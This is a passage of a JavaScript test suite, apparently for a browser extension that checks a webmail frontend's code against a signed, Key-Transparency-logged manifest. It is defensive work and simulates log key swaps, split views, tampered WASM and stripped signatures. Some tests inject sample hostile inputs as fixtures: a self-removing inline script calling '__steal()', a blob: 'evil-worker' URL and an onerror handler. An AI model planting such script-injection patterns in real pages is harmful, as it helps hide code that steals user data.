import assert from "node:assert/strict"
import { readFileSync } from "node:fs"
import { dirname, join } from "node:path"
import test from "node:test"
import { fileURLToPath } from "node:url"
import vm from "node:vm"

import {
  FRONTEND_MANIFEST_KT_ADDRESS,
  KIND_MANIFEST,
  canonicalManifestJson,
  checkReport,
  computeManifestFingerprint,
  verifyConsistencyProof,
  verifyPage
} from "./lib/code_verify.js"
import { keygen as mlDsa65Keygen, sign as mlDsa65Sign } from "./lib/ml_dsa65.js"
import {
  OFFICIAL_ELEKTRINE_ONION_HOSTS,
  RELEASE_PQ_PUBLIC_KEYS,
  RELEASE_PUBLIC_KEYS,
  clearPinnedKtLogStatesForTests,
  getPinnedBuildManifest,
  getPinnedKtLogState,
  isOfficialElektrineOrigin,
  normalizeOrigin,
  pinnedTrustForOrigin,
  sameNormalizedOrigin
} from "./lib/release_key.js"

const here = dirname(fileURLToPath(import.meta.url))
const origin = "https://mail.elektrine.test"
const b64 = (bytes) => Buffer.from(bytes).toString("base64")
const encoder = new TextEncoder()

async function sha256(...parts) {
  const total = parts.reduce((sum, p) => sum + p.length, 0)
  const buf = new Uint8Array(total)
  let off = 0
  for (const p of parts) {
    buf.set(p, off)
    off += p.length
  }
  return new Uint8Array(await crypto.subtle.digest("SHA-256", buf))
}

const leafHash = (leaf) => sha256(new Uint8Array([0]), leaf)
const nodeHash = (left, right) => sha256(new Uint8Array([1]), left, right)

function largestPowerOfTwoLessThan(n) {
  let k = 1
  while (k * 2 < n) k *= 2
  return k
}

async function merkleRoot(hashes) {
  if (hashes.length === 0) return sha256(new Uint8Array(0))
  if (hashes.length === 1) return hashes[0]
  const k = largestPowerOfTwoLessThan(hashes.length)
  return nodeHash(await merkleRoot(hashes.slice(0, k)), await merkleRoot(hashes.slice(k)))
}

async function merkleInclusionPath(hashes, position) {
  if (hashes.length <= 1) return []
  const k = largestPowerOfTwoLessThan(hashes.length)
  if (position < k) {
    return [...(await merkleInclusionPath(hashes.slice(0, k), position)), await merkleRoot(hashes.slice(k))]
  }
  return [
    ...(await merkleInclusionPath(hashes.slice(k), position - k)),
    await merkleRoot(hashes.slice(0, k))
  ]
}

async function merkleSubproof(hashes, m, b) {
  if (hashes.length === m) {
    return b ? [] : [await merkleRoot(hashes)]
  }
  const k = largestPowerOfTwoLessThan(hashes.length)
  const left = hashes.slice(0, k)
  const right = hashes.slice(k)
  if (m <= k) {
    return [...(await merkleSubproof(left, m, b)), await merkleRoot(right)]
  }
  return [...(await merkleSubproof(right, m - k, false)), await merkleRoot(left)]
}

async function makeWitness(name, format = "c2sp") {
  const keys = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"])
  const pubBytes = new Uint8Array(await crypto.subtle.exportKey("raw", keys.publicKey))
  const pubB64 = b64(pubBytes)
  const kid = (await sha256(encoder.encode(name), new Uint8Array([0x0a, 0x04]), pubBytes)).slice(0, 4)

  async function cosign(body, tsSec) {
    const tsBytes = new Uint8Array(8)
    new DataView(tsBytes.buffer).setBigUint64(0, BigInt(tsSec), false)
    const msg =
      format === "c2sp"
        ? encoder.encode(`cosignature/v1\ntime ${tsSec}\n${body}`)
        : new Uint8Array([...encoder.encode(body), ...tsBytes])
    const sig = new Uint8Array(await crypto.subtle.sign({ name: "Ed25519" }, keys.privateKey, msg))
    return `\u2014 ${name} ${b64(new Uint8Array([...kid, ...tsBytes, ...sig]))}`
  }

  return { name, public_key: pubB64, cosign }
}

async function buildKtManifestServer({
  assets,
  inline = ["sha256-THEME"],
  version = "2.0.0",
  withReleaseSignature = true,
  logKeys = null,
  endorsements = [],
  includeLeafInKt = true,
  witnessSigners = [],
  witnessQuorum = undefined,
  ktOrigin = "elektrine.com/kt/v1",
  extraFillerLeaves = 0,
  serveConsistencyEndpoint = false,
  tamperConsistency = false,
  omitBuildKt = false,
  overrideTreeSize = null,
  overrideRootB64 = null
}) {
  const releaseKeys = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"])
  const releasePubB64 = b64(new Uint8Array(await crypto.subtle.exportKey("raw", releaseKeys.publicKey)))

  const ktKeys =
    logKeys || (await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]))
  const ktPubBytes = new Uint8Array(await crypto.subtle.exportKey("raw", ktKeys.publicKey))
  const ktPubB64 = b64(ktPubBytes)

  const manifestObj = {
    format: "elektrine-frontend-manifest-v1",
    version,
    algorithm: "sha384",
    assets,
    inline
  }
  const manifestJson = JSON.stringify(manifestObj)
  const releaseSig = new Uint8Array(
    await crypto.subtle.sign({ name: "Ed25519" }, releaseKeys.privateKey, encoder.encode(manifestJson))
  )

  const manifestFp = await computeManifestFingerprint(manifestObj)
  const fpHex = manifestFp.slice("manifest:".length)
  const addrHash = await sha256(encoder.encode(`elektrine-kt:${FRONTEND_MANIFEST_KT_ADDRESS}`))

  const leaf = new Uint8Array(1 + 32 + 1 + 1 + 32 + 8)
  leaf[0] = 1
  leaf.set(addrHash, 1)
  leaf[33] = KIND_MANIFEST
  leaf[34] = 32
  leaf.set(Buffer.from(fpHex, "hex"), 35)

  const otherAddr = await sha256(encoder.encode("elektrine-kt:alice@elektrine.test"))
  const otherLeaf = new Uint8Array(1 + 32 + 1 + 1 + 20 + 8)
  otherLeaf[0] = 1
  otherLeaf.set(otherAddr, 1)
  otherLeaf[33] = 1
  otherLeaf[34] = 20
  otherLeaf.set(Buffer.alloc(20, 0x11), 35)

  const rawLeaves = [otherLeaf]
  if (includeLeafInKt) rawLeaves.push(leaf)
  for (let i = 0; i < extraFillerLeaves; i += 1) {
    const filler = new Uint8Array(1 + 32 + 1 + 1 + 20 + 8)
    filler[0] = 1
    filler.set(otherAddr, 1)
    filler[33] = 1
    filler[34] = 20
    filler.set(Buffer.alloc(20, 0x20 + i), 35)
    rawLeaves.push(filler)
  }

  const allLeafHashes = await Promise.all(rawLeaves.map(leafHash))
  const treeSize = overrideTreeSize !== null ? overrideTreeSize : rawLeaves.length
  const computedRootBytes = await merkleRoot(allLeafHashes)
  const rootBytes = overrideRootB64 ? Buffer.from(overrideRootB64, "base64") : computedRootBytes
  const rootB64 = b64(rootBytes)

  const headMsg = new Uint8Array(20 + 8 + 32 + 8)
  const view = new DataView(headMsg.buffer)
  headMsg.set(encoder.encode("elektrine-kt-head-v1"), 0)
  view.setBigUint64(20, BigInt(treeSize), false)
  headMsg.set(rootBytes, 28)
  view.setBigUint64(60, 1_700_000_000_000n, false)
  const headSig = new Uint8Array(await crypto.subtle.sign({ name: "Ed25519" }, ktKeys.privateKey, headMsg))

  const body = `${ktOrigin}\n${treeSize}\n${rootB64}\n`
  const logKid = (await sha256(encoder.encode(ktOrigin), new Uint8Array([0x0a, 0x04]), ktPubBytes)).slice(0, 4)
  const logNoteSig = new Uint8Array(
    await crypto.subtle.sign({ name: "Ed25519" }, ktKeys.privateKey, encoder.encode(body))
  )
  const sigLines = [`\u2014 ${ktOrigin} ${b64(new Uint8Array([...logKid, ...logNoteSig]))}`]
  for (const signFn of witnessSigners) {
    sigLines.push(await signFn(body))
  }
  const checkpointNote = `${body}\n${sigLines.join("\n")}\n`

  const buildResponse = {
    version,
    algorithm: "sha384",
    assets,
    inline,
    signed: withReleaseSignature ? { manifest: manifestJson, signature: b64(releaseSig) } : null,
    kt: omitBuildKt
      ? null
      : {
          address: FRONTEND_MANIFEST_KT_ADDRESS,
          fingerprint: manifestFp
        }
  }

  const manifestPos = 1
  const inclusionPath = includeLeafInKt
    ? (await merkleInclusionPath(allLeafHashes, manifestPos)).map(b64)
    : []

  const fetchImpl = async (url) => {
    const parsed = new URL(url)
    if (parsed.pathname === "/.well-known/elektrine-build.json") {
      return { ok: true, status: 200, json: async () => buildResponse }
    }
    if (parsed.pathname === "/api/kt/head") {
      return {
        ok: true,
        status: 200,
        json: async () => ({
          size: treeSize,
          root: rootB64,
          timestamp: 1_700_000_000_000,
          public_key: ktPubB64,
          signature: b64(headSig),
          endorsements,
          ...(witnessQuorum !== undefined ? { witness_quorum: witnessQuorum } : {})
        })
      }
    }
    if (parsed.pathname === "/api/kt/checkpoint") {
      return { ok: true, status: 200, text: async () => checkpointNote, json: async () => checkpointNote }
    }
    if (parsed.pathname === "/api/kt/consistency" && serveConsistencyEndpoint) {
      const oldSize = Number(parsed.searchParams.get("old_size"))
      const newSize = Number(parsed.searchParams.get("new_size"))
      const nodes = await merkleSubproof(allLeafHashes.slice(0, newSize), oldSize, true)
      if (tamperConsistency && nodes.length > 0) {
        const bad = new Uint8Array(nodes[0])
        bad[0] ^= 0xff
        nodes[0] = bad
      }
      return {
        ok: true,
        status: 200,
        json: async () => ({ old_size: oldSize, new_size: newSize, proof: nodes.map(b64) })
      }
    }
    if (parsed.pathname === "/api/kt/proof") {
      if (!includeLeafInKt || parsed.searchParams.get("fingerprint") !== manifestFp) {
        return { ok: false, status: 404, json: async () => ({ error: "not_found" }) }
      }
      return {
        ok: true,
        status: 200,
        json: async () => ({
          leaf: b64(leaf),
          position: manifestPos,
          size: treeSize,
          path: inclusionPath
        })
      }
    }
    return { ok: false, status: 404, json: async () => ({ error: "not_found" }) }
  }

  return { releasePubB64, ktKeys, ktPubB64, rootB64, manifestFp, buildResponse, fetchImpl, allLeafHashes }
}

const sampleAssets = {
  "/assets/app.js": "sha384-APP",
  "/assets/app.css": "sha384-CSS",
  "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM",
  "/sw.js": "sha384-SW"
}

const sampleReport = {
  tags: [
    { url: `${origin}/assets/app.js`, integrity: "sha384-APP" },
    { url: `${origin}/assets/app.css`, integrity: "sha384-CSS" }
  ],
  inline: ["sha256-THEME"],
  resources: [
    { url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: "sha384-WASM" },
    { url: `${origin}/sw.js`, hash: "sha384-SW" }
  ],
  wasmIntegrityMeta: {
    "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
  }
}

const ktOnlyReport = {
  ...sampleReport,
  inline: []
}

test("manifest.json configures code_verify_content.js at document_start across all_frames", () => {
  const manifest = JSON.parse(readFileSync(join(here, "manifest.json"), "utf8"))
  const entry = manifest.content_scripts.find((cs) => cs.js?.includes("code_verify_content.js"))
  assert.ok(entry, "code_verify_content.js content script entry exists")
  assert.equal(entry.run_at, "document_start")
  assert.equal(entry.all_frames, true)
})

test("canonicalManifestJson sorts asset paths deterministically", () => {
  const jsonA = canonicalManifestJson({
    assets: { "/sw.js": "sha384-SW", "/assets/app.js": "sha384-APP" }
  })
  const jsonB = canonicalManifestJson({
    assets: { "/assets/app.js": "sha384-APP", "/sw.js": "sha384-SW" }
  })
  assert.equal(jsonA, jsonB)
  assert.equal(
    jsonA,
    '{"format":"elektrine-frontend-manifest-v1","algorithm":"sha384","assets":{"/assets/app.js":"sha384-APP","/sw.js":"sha384-SW"}}'
  )
})

test("verifies frontend manifest via Key Transparency inclusion proof + M-of-N witness quorum without offline key", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const nowSec = 1_700_000_100
  const w1 = await makeWitness("w1.elektrine.org", "c2sp")
  const w2 = await makeWitness("w2.elektrine.org", "compact")

  const server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    witnessSigners: [(body) => w1.cosign(body, nowSec - 10), (body) => w2.cosign(body, nowSec - 5)]
  })

  const res = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [],
    witnesses: [
      { name: w1.name, public_key: w1.public_key },
      { name: w2.name, public_key: w2.public_key }
    ],
    witnessQuorum: 2,
    nowSec
  })

  assert.equal(res.status, "verified")
  assert.equal(res.version, "2.0.0")

  // Verify TOFU log key and minQuorum were pinned in storage for this origin.
  const pinned = await getPinnedKtLogState(origin)
  assert.equal(pinned?.log_key, server.ktPubB64)
  assert.equal(pinned?.size, 2)
  assert.equal(pinned?.minQuorum, 2)

  // Tampered .wasm binary hash fails page verification!
  const tamperedWasmReport = {
    ...ktOnlyReport,
    resources: [
      { url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: "sha384-TAMPERED" },
      { url: `${origin}/sw.js`, hash: "sha384-SW" }
    ]
  }
  const wasmFail = await verifyPage(origin, tamperedWasmReport, {
    fetchImpl: server.fetchImpl,
    publicKeys: [],
    witnesses: [
      { name: w1.name, public_key: w1.public_key },
      { name: w2.name, public_key: w2.public_key }
    ],
    witnessQuorum: 2,
    nowSec
  })
  assert.equal(wasmFail.status, "failed")
  assert.match(wasmFail.problems[0], /elektrine_wasm_bg\.wasm/)
})

test("defense-in-depth requires BOTH offline release signature AND KT inclusion when both are present", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const unloggedServer = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: true,
    includeLeafInKt: false
  })

  const missingKtResult = await verifyPage(origin, sampleReport, {
    fetchImpl: unloggedServer.fetchImpl,
    publicKeys: [unloggedServer.releasePubB64]
  })
  assert.equal(missingKtResult.status, "failed")
  assert.match(missingKtResult.problems[0], /Key Transparency/)

  const validBoth = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: true,
    includeLeafInKt: true
  })
  const okResult = await verifyPage(origin, sampleReport, {
    fetchImpl: validBoth.fetchImpl,
    publicKeys: [validBoth.releasePubB64]
  })
  assert.equal(okResult.status, "verified")
})

test("TOFU KT key pinning rejects unendorsed log key swap and accepts endorsed rotation", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const initial = await buildKtManifestServer({ assets: sampleAssets, withReleaseSignature: false })
  const firstVerify = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: initial.fetchImpl,
    publicKeys: []
  })
  assert.equal(firstVerify.status, "verified")

  const rogue = await buildKtManifestServer({ assets: sampleAssets, withReleaseSignature: false })
  const rogueVerify = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: rogue.fetchImpl,
    publicKeys: []
  })
  assert.equal(rogueVerify.status, "failed")
  assert.match(rogueVerify.problems[0], /without endorsement/)

  const newPubBytes = Buffer.from(rogue.ktPubB64, "base64")
  const endorseMsg = new Uint8Array([...encoder.encode("elektrine-kt-endorse-v1"), ...newPubBytes])
  const endorseSig = new Uint8Array(
    await crypto.subtle.sign({ name: "Ed25519" }, initial.ktKeys.privateKey, endorseMsg)
  )
  const endorsed = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: rogue.ktKeys,
    endorsements: [{ old_key: initial.ktPubB64, signature: b64(endorseSig) }]
  })
  const rotatedVerify = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: endorsed.fetchImpl,
    publicKeys: []
  })
  assert.equal(rotatedVerify.status, "verified")
})

test("TOFU fails closed (status: invalid) on missing build.kt, shrunk log, conflicting root, or witness quorum downgrade", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const nowSec = 1_700_000_100
  const w1 = await makeWitness("w1.elektrine.org", "c2sp")
  const w2 = await makeWitness("w2.elektrine.org", "c2sp")

  const initial = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    witnessSigners: [(body) => w1.cosign(body, nowSec - 10), (body) => w2.cosign(body, nowSec - 5)],
    witnessQuorum: 2,
    extraFillerLeaves: 1 // tree size = 3
  })
  const first = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: initial.fetchImpl,
    publicKeys: [],
    witnesses: [
      { name: w1.name, public_key: w1.public_key },
      { name: w2.name, public_key: w2.public_key }
    ],
    nowSec
  })
  assert.equal(first.status, "verified")
  const pinned = await getPinnedKtLogState(origin)
  assert.equal(pinned?.size, 3)
  assert.equal(pinned?.minQuorum, 2)

  // 1) Stripping build.kt after TOFU must fail closed with status: "invalid" (never "unconfigured"!)
  const strippedKt = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: initial.ktKeys,
    omitBuildKt: true
  })
  const resStripped = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: strippedKt.fetchImpl,
    publicKeys: []
  })
  assert.equal(resStripped.status, "invalid")

  // 2) Shrinking head.size below tofuState.size must fail closed with status: "invalid"
  const shrunk = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: initial.ktKeys,
    witnessSigners: [(body) => w1.cosign(body, nowSec - 2), (body) => w2.cosign(body, nowSec - 1)],
    witnessQuorum: 2,
    extraFillerLeaves: 0 // tree size = 2 < 3
  })
  const resShrunk = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: shrunk.fetchImpl,
    publicKeys: [],
    witnesses: [
      { name: w1.name, public_key: w1.public_key },
      { name: w2.name, public_key: w2.public_key }
    ],
    nowSec
  })
  assert.equal(resShrunk.status, "invalid")

  // 3) Same size (3) with conflicting root must fail closed with status: "invalid"
  const fakeRoot = b64(new Uint8Array(32).fill(0xaa))
  const conflicting = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: initial.ktKeys,
    witnessSigners: [(body) => w1.cosign(body, nowSec - 2), (body) => w2.cosign(body, nowSec - 1)],
    witnessQuorum: 2,
    extraFillerLeaves: 1,
    overrideRootB64: fakeRoot
  })
  const resConflict = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: conflicting.fetchImpl,
    publicKeys: [],
    witnesses: [
      { name: w1.name, public_key: w1.public_key },
      { name: w2.name, public_key: w2.public_key }
    ],
    nowSec
  })
  assert.equal(resConflict.status, "invalid")

  // 4) Dropping witness_quorum from 2 to 1 (or 0) must fail closed with status: "invalid"
  const downgradedQuorum = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: initial.ktKeys,
    witnessSigners: [(body) => w1.cosign(body, nowSec - 2)],
    witnessQuorum: 1,
    extraFillerLeaves: 1
  })
  const resQuorumDrop = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: downgradedQuorum.fetchImpl,
    publicKeys: [],
    witnesses: [
      { name: w1.name, public_key: w1.public_key },
      { name: w2.name, public_key: w2.public_key }
    ],
    nowSec
  })
  assert.equal(resQuorumDrop.status, "invalid")
})

test("verifies RFC 6962 Merkle consistency proofs on log growth and rejects split-view logs", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  // Visit 1: tree size = 2
  const v1Server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    serveConsistencyEndpoint: true
  })
  const r1 = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: v1Server.fetchImpl,
    publicKeys: []
  })
  assert.equal(r1.status, "verified")

  // Visit 2: log grows to size = 5 with valid consistency proof
  const v2Server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: v1Server.ktKeys,
    extraFillerLeaves: 3, // size = 5
    serveConsistencyEndpoint: true
  })
  const r2 = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: v2Server.fetchImpl,
    publicKeys: []
  })
  assert.equal(r2.status, "verified")
  assert.equal((await getPinnedKtLogState(origin))?.size, 5)

  // Visit 3: log grows to size = 7 with tampered consistency proof -> fails closed ("invalid")!
  const splitServer = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: v1Server.ktKeys,
    extraFillerLeaves: 5, // size = 7
    serveConsistencyEndpoint: true,
    tamperConsistency: true
  })
  const r3 = await verifyPage(origin, ktOnlyReport, {
    fetchImpl: splitServer.fetchImpl,
    publicKeys: []
  })
  assert.equal(r3.status, "invalid")
  assert.match(r3.problems[0], /consistency/)

  // Direct unit check on verifyConsistencyProof
  const subproof2to5 = (await merkleSubproof(v2Server.allLeafHashes, 2, true)).map(b64)
  assert.equal(
    await verifyConsistencyProof(2, 5, v1Server.rootB64, v2Server.rootB64, subproof2to5),
    true
  )
})

test("code_verify_content.js captures transient self-removing scripts, inline handlers, unsafe URLs, and retains resources across multiple reports", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  const wasmPayload = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00])
  const expectedDigest = Buffer.from(await crypto.subtle.digest("SHA-384", wasmPayload)).toString("base64")
  const expectedSri = `sha384-${expectedDigest}`

  const transientCode = "window.__steal(); document.currentScript.remove();"
  const expectedTransientHash = `sha256-${Buffer.from(
    await crypto.subtle.digest("SHA-256", encoder.encode(transientCode))
  ).toString("base64")}`

  const sentReports = []
  let enabledCallback = null
  let mutationCallback = null
  let observedOptions = null
  let scheduledFn = null

  const mockChrome = {
    runtime: {
      lastError: null,
      sendMessage(payload, cb) {
        if (payload.type === "code-verify:enabled") {
          enabledCallback = cb
          return
        }
        if (payload.type === "code-verify:report") {
          sentReports.push(payload.report)
          cb({ status: "failed" })
        }
      }
    }
  }

  let currentScripts = [
    { type: "module", src: `${origin}/assets/app.js`, integrity: "sha384-APP" },
    { type: "", src: "", textContent: "   " }
  ]

  const mockDocument = {
    documentElement: {},
    querySelectorAll(selector) {
      if (selector === "script") return currentScripts
      return []
    }
  }

  const mockPerformance = {
    getEntriesByType(type) {
      if (type !== "resource") return []
      return [
        { name: `${origin}/wasm/elektrine_wasm_bg.wasm`, initiatorType: "fetch" },
        { name: `${origin}/images/avatar.png`, initiatorType: "img" },
        { name: `${origin}/images/home/figure-grain.webp`, initiatorType: "css" },
        { name: `${origin}/fonts/Geist-latin.woff2`, initiatorType: "css" },
        { name: `${origin}/site.webmanifest`, initiatorType: "link" }
      ]
    }
  }

  const appPayload = encoder.encode("console.log('verified app');")
  const expectedAppSri = `sha384-${Buffer.from(
    await crypto.subtle.digest("SHA-384", appPayload)
  ).toString("base64")}`

  const mockFetch = async (url) => {
    if (url === `${origin}/assets/app.js`) {
      return {
        ok: true,
        arrayBuffer: async () => appPayload.buffer.slice(appPayload.byteOffset, appPayload.byteOffset + appPayload.byteLength)
      }
    }
    assert.equal(url, `${origin}/wasm/elektrine_wasm_bg.wasm`)
    return {
      ok: true,
      arrayBuffer: async () => wasmPayload.buffer
    }
  }

  class MockMutationObserver {
    constructor(cb) {
      mutationCallback = cb
    }
    observe(_target, options) {
      observedOptions = options
    }
    disconnect() {}
  }

  const runner = new Function(
    "chrome",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "TextEncoder",
    "URL",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    contentScript
  )

  runner(
    mockChrome,
    mockDocument,
    new URL(`${origin}/mail`),
    { serviceWorker: null },
    mockPerformance,
    mockFetch,
    globalThis.crypto,
    globalThis.btoa,
    globalThis.TextEncoder,
    globalThis.URL,
    MockMutationObserver,
    (fn) => {
      scheduledFn = fn
      return 1
    },
    () => {}
  )

  // MutationObserver MUST be attached synchronously BEFORE code-verify:enabled resolves!
  assert.ok(mutationCallback, "MutationObserver attached at document_start before IPC roundtrip")
  assert.deepEqual(observedOptions, { subtree: true, childList: true, attributes: true })

  // Simulate a transient inline <script> that executes & removes itself before enabled resolves,
  // plus an inline onerror handler and blob: script URL!
  mutationCallback([
    {
      type: "childList",
      addedNodes: [
        { nodeName: "SCRIPT", type: "", src: "", textContent: transientCode },
        { nodeName: "SCRIPT", type: "", src: `blob:${origin}/evil-worker` },
        {
          nodeName: "IMG",
          attributes: [{ name: "onerror", value: "evil()" }]
        }
      ]
    }
  ])
  // Note currentScripts does NOT contain the transient script (it removed itself!).

  // Now resolve code-verify:enabled and run first report()
  enabledCallback({ enabled: true })
  await Promise.resolve()
  assert.ok(scheduledFn)
  await scheduledFn()

  assert.equal(sentReports.length, 1)
  assert.equal(sentReports[0].tags[0].hash, expectedAppSri)
  assert.equal(sentReports[0].inline.includes(expectedTransientHash), true)
  assert.deepEqual(sentReports[0].inlineHandlers, ["img[onerror]"])
  assert.equal(sentReports[0].unsafeUrls.includes(`blob:${origin}/evil-worker`), true)
  assert.deepEqual(sentReports[0].resources, [
    { url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: expectedSri, initiatorType: "fetch" }
  ])

  // Trigger a second report() (e.g. later DOM mutation) and verify previously discovered
  // resources and transient inline hashes are NEVER dropped!
  mutationCallback([
    {
      type: "attributes",
      attributeName: "onclick",
      target: { nodeName: "DIV", hasAttribute: () => true }
    }
  ])
  await scheduledFn()

  assert.equal(sentReports.length, 2)
  assert.equal(sentReports[1].inline.includes(expectedTransientHash), true)
  assert.deepEqual(sentReports[1].resources, [
    { url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: expectedSri, initiatorType: "fetch" }
  ])
  assert.deepEqual(sentReports[1].inlineHandlers, ["img[onerror]", "div[onclick]"])
})

test("verifies <meta name='elektrine-wasm-integrity'>, pins /api/build-manifest, and blocks password inputs on tampered code", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const server = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: true
  })

  // Serve manifest from /api/build-manifest (even if /.well-known/elektrine-build.json returns 404)
  const apiManifestFetch = async (url) => {
    const parsed = new URL(url)
    if (parsed.pathname === "/.well-known/elektrine-build.json") {
      return { ok: false, status: 404, json: async () => ({ error: "not_found" }) }
    }
    if (parsed.pathname === "/api/build-manifest") {
      return { ok: true, status: 200, json: async () => server.buildResponse }
    }
    return server.fetchImpl(url)
  }

  // 1) Matching <meta name="elektrine-wasm-integrity"> verifies and pins manifest + wasmAssets
  const validMetaReport = {
    ...sampleReport,
    wasmIntegrityMeta: {
      "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
    }
  }
  const okRes = await verifyPage(origin, validMetaReport, {
    fetchImpl: apiManifestFetch,
    publicKeys: [server.releasePubB64]
  })
  assert.equal(okRes.status, "verified")

  const pinnedManifest = await getPinnedBuildManifest(origin)
  assert.equal(pinnedManifest?.fingerprint, server.manifestFp)
  assert.equal(pinnedManifest?.version, "2.0.0")
  assert.deepEqual(pinnedManifest?.wasmAssets, {
    "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
  })
  assert.deepEqual(pinnedManifest?.verifiedBy, {
    releaseKey: true,
    keyTransparency: true
  })

  // 2) Tampered <meta name="elektrine-wasm-integrity"> fails verification BEFORE wasm is loaded
  const tamperedMetaReport = {
    tags: sampleReport.tags,
    inline: sampleReport.inline,
    resources: [],
    wasmIntegrityMeta: {
      "/wasm/elektrine_wasm_bg.wasm": "sha384-BACKDOORED_WASM"
    }
  }
  const badMetaRes = await verifyPage(origin, tamperedMetaReport, {
    fetchImpl: apiManifestFetch,
    publicKeys: [server.releasePubB64]
  })
  assert.equal(badMetaRes.status, "failed")
  assert.match(badMetaRes.problems[0], /WASM integrity meta tag differs/)

  // 3) Stripping release signature after manifest pin with releaseKey: true fails closed ("invalid")
  const unsignedServer = await buildKtManifestServer({
    assets: sampleAssets,
    withReleaseSignature: false,
    logKeys: server.ktKeys
  })
  const strippedSigRes = await verifyPage(origin, validMetaReport, {
    fetchImpl: unsignedServer.fetchImpl,
    publicKeys: [server.releasePubB64]
  })
  assert.equal(strippedSigRes.status, "invalid")
  assert.match(strippedSigRes.problems[0], /release-signed frontend manifest/)

  // 4) Content script extracts <meta name="elektrine-wasm-integrity"> and locks password/vault inputs on failure
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let scheduled = null
  const sent = []
  const passwordInput = {
    nodeName: "INPUT",
    type: "password",
    value: "super-secret-password",
    disabled: false,
    readOnly: false,
    attrs: {},
    setAttribute(k, v) {
      this.attrs[k] = v
    }
  }
  const wasmMetaNode = {
    nodeName: "META",
    name: "elektrine-wasm-integrity",
    content: JSON.stringify({ "/wasm/elektrine_wasm_bg.wasm": "sha384-EVIL" })
  }
  const appendedBanners = []

  const mockDoc = {
    documentElement: {
      prepend(el) {
        appendedBanners.push(el)
      }
    },
    createElement(tag) {
      return {
        tagName: tag.toUpperCase(),
        id: "",
        textContent: "",
        attrs: {},
        setAttribute(k, v) {
          this.attrs[k] = v
        }
      }
    },
    getElementById(id) {
      return appendedBanners.find((b) => b.id === id) || null
    },
    querySelectorAll(selector) {
      if (selector === "script") return []
      if (selector.includes("elektrine-wasm-integrity")) return [wasmMetaNode]
      if (selector.includes("input[type='password']")) return [passwordInput]
      return []
    }
  }

  const runner = new Function(
    "chrome",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "TextEncoder",
    "URL",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    contentScript
  )

  runner(
    {
      runtime: {
        lastError: null,
        sendMessage(payload, cb) {
          if (payload.type === "code-verify:enabled") {
            enabledCb = cb
            return
          }
          if (payload.type === "code-verify:report") {
            sent.push(payload.report)
            cb({
              status: "failed",
              problems: ["WASM integrity meta tag differs from the signed release: /wasm/elektrine_wasm_bg.wasm"]
            })
          }
        }
      }
    },
    mockDoc,
    new URL(`${origin}/account/encrypted-data`),
    { serviceWorker: null },
    { getEntriesByType: () => [] },
    async () => ({ ok: false }),
    globalThis.crypto,
    globalThis.btoa,
    globalThis.TextEncoder,
    globalThis.URL,
    class {
      observe() {}
      disconnect() {}
    },
    (fn) => {
      scheduled = fn
      return 1
    },
    () => {}
  )

  enabledCb({ enabled: true })
  await Promise.resolve()
  await scheduled()

  assert.equal(sent.length, 1)
  assert.deepEqual(sent[0].wasmIntegrityMeta, {
    "/wasm/elektrine_wasm_bg.wasm": "sha384-EVIL"
  })
  assert.equal(passwordInput.value, "")
  assert.equal(passwordInput.disabled, true)
  assert.equal(passwordInput.readOnly, true)
  assert.equal(passwordInput.attrs["data-elektrine-code-blocked"], "true")
  assert.equal(appendedBanners.length, 1)
